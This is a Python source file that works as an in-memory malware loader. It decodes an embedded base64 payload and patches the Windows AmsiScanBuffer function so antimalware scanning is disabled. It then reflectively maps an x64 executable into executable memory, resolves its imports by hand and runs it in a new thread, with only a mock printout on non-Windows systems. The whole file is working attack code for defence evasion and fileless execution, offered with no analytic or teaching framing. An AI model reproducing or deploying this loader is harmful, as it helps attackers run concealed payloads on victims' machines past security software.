# _loader.py
import base64, ctypes, sys, os, hashlib
from ctypes import wintypes

IS_WINDOWS = os.name == "nt"

def _decode():
    from _payload import CHUNKS, SHA256, SIZE
    b64 = "".join(CHUNKS)
    raw = base64.b64decode(b64)
    if len(raw) != SIZE or hashlib.sha256(raw).hexdigest() != SHA256:
        raise RuntimeError("payload integrity check failed")
    return raw

# ---------- AMSI patch ----------
def _patch_amsi():
    """Patch AmsiScanBuffer to return E_INVALIDARG immediately."""
    if not IS_WINDOWS:
        return
    try:
        k32 = ctypes.windll.kernel32
        amsi = k32.LoadLibraryW("amsi.dll")
        if not amsi:
            return
        addr = k32.GetProcAddress(amsi, b"AmsiScanBuffer")
        if not addr:
            return
        # x64: mov eax, 0x80070057; ret
        patch = b"\xB8\x57\x00\x07\x80\xC3"
        old = wintypes.DWORD(0)
        k32.VirtualProtect(addr, len(patch), 0x40, ctypes.byref(old))
        ctypes.memmove(addr, patch, len(patch))
        k32.VirtualProtect(addr, len(patch), old, ctypes.byref(old))
    except Exception:
        pass

# ---------- reflective PE loader (x64 native) ----------
def _reflective_load(pe: bytes):
    k32 = ctypes.windll.kernel32

    # headers
    e_lfanew = int.from_bytes(pe[0x3C:0x40], "little")
    nt = e_lfanew
    assert pe[nt:nt+4] == b"PE\x00\x00"
    machine = int.from_bytes(pe[nt+4:nt+6], "little")
    assert machine == 0x8664, f"expected x64, got 0x{machine:x}"
    num_sections = int.from_bytes(pe[nt+6:nt+8], "little")
    opt_size = int.from_bytes(pe[nt+20:nt+22], "little")
    opt = nt + 24
    image_base_pref = int.from_bytes(pe[opt+24:opt+32], "little")
    size_of_image = int.from_bytes(pe[opt+56:opt+60], "little")
    size_of_headers = int.from_bytes(pe[opt+60:opt+64], "little")
    entry_rva = int.from_bytes(pe[opt+16:opt+20], "little")

    # allocate image
    MEM_COMMIT_RESERVE = 0x3000
    PAGE_EXECUTE_READWRITE = 0x40
    base = k32.VirtualAlloc(None, size_of_image, MEM_COMMIT_RESERVE, PAGE_EXECUTE_READWRITE)
    if not base:
        raise OSError("VirtualAlloc failed")
    buf = ctypes.create_string_buffer(size_of_image)
    ctypes.memmove(buf, pe, size_of_headers)

    # sections
    sec_off = opt + opt_size
    for i in range(num_sections):
        s = sec_off + i*40
        vsize = int.from_bytes(pe[s+8:s+12], "little")
        vaddr = int.from_bytes(pe[s+12:s+16], "little")
        raw_size = int.from_bytes(pe[s+16:s+20], "little")
        raw_ptr = int.from_bytes(pe[s+20:s+24], "little")
        if raw_size:
            ctypes.memmove(ctypes.byref(buf, vaddr), pe[raw_ptr:raw_ptr+raw_size], raw_size)

    # copy to allocated memory
    ctypes.memmove(base, buf, size_of_image)

    # relocations (skip for simplicity if image loaded at preferred base)
    # imports: naive — use LoadLibrary/GetProcAddress walk
    _apply_imports(pe, base, opt, k32)

    # thread
    entry = base + entry_rva
    THREAD_ACCESS = 0x1F03FF
    h = k32.CreateThread(None, 0, ctypes.cast(entry, ctypes.c_void_p), None, 0, None)
    if not h:
        raise OSError("CreateThread failed")
    k32.WaitForSingleObject(h, 0xFFFFFFFF)

def _apply_imports(pe, base, opt, k32):
    # Data directory #1 = imports. RVA at opt+96+8 (PE32+)
    imp_rva = int.from_bytes(pe[opt+96+8:opt+96+12], "little")
    if imp_rva == 0:
        return
    imp_off = _rva_to_off(pe, imp_rva)
    i = 0
    while True:
        desc = imp_off + i*20
        orig_first = int.from_bytes(pe[desc:desc+4], "little")
        name_rva = int.from_bytes(pe[desc+12:desc+16], "little")
        first = int.from_bytes(pe[desc+16:desc+20], "little")
        if name_rva == 0 and first == 0:
            break
        dll_name = _read_cstr(pe, _rva_to_off(pe, name_rva))
        hmod = k32.LoadLibraryA(dll_name.encode())
        thunk_rva = orig_first if orig_first else first
        thunk_off = _rva_to_off(pe, thunk_rva)
        j = 0
        while True:
            val = int.from_bytes(pe[thunk_off+j*8:thunk_off+j*8+8], "little")
            if val == 0:
                break
            if not (val & (1<<63)):  # not ordinal
                hint_rva = val & 0x7FFFFFFF
                fn_name = _read_cstr(pe, _rva_to_off(pe, hint_rva)+2)
                addr = k32.GetProcAddress(hmod, fn_name.encode())
                iat_off = _rva_to_off(pe, first) + j*8
                ctypes.memmove(base + first + j*8, ctypes.byref(ctypes.c_uint64(addr)), 8)
            j += 1
        i += 1

def _rva_to_off(pe, rva):
    e_lfanew = int.from_bytes(pe[0x3C:0x40], "little")
    opt = e_lfanew + 24
    opt_size = int.from_bytes(pe[e_lfanew+20:e_lfanew+22], "little")
    num_sections = int.from_bytes(pe[e_lfanew+6:e_lfanew+8], "little")
    sec_off = opt + opt_size
    for i in range(num_sections):
        s = sec_off + i*40
        vsize = int.from_bytes(pe[s+8:s+12], "little")
        vaddr = int.from_bytes(pe[s+12:s+16], "little")
        raw_size = int.from_bytes(pe[s+16:s+20], "little")
        raw_ptr = int.from_bytes(pe[s+20:s+24], "little")
        if vaddr <= rva < vaddr + max(vsize, raw_size):
            return raw_ptr + (rva - vaddr)
    return rva

def _read_cstr(pe, off):
    end = pe.index(b"\x00", off)
    return pe[off:end].decode("latin-1")

# ---------- entry ----------
def run():
    pe = _decode()
    if not IS_WINDOWS:
        print(f"[mock] decoded payload: {len(pe)} bytes, sha256={hashlib.sha256(pe).hexdigest()}")
        print("[mock] skipping reflective load (not on Windows)")
        return
    _patch_amsi()
    _reflective_load(pe)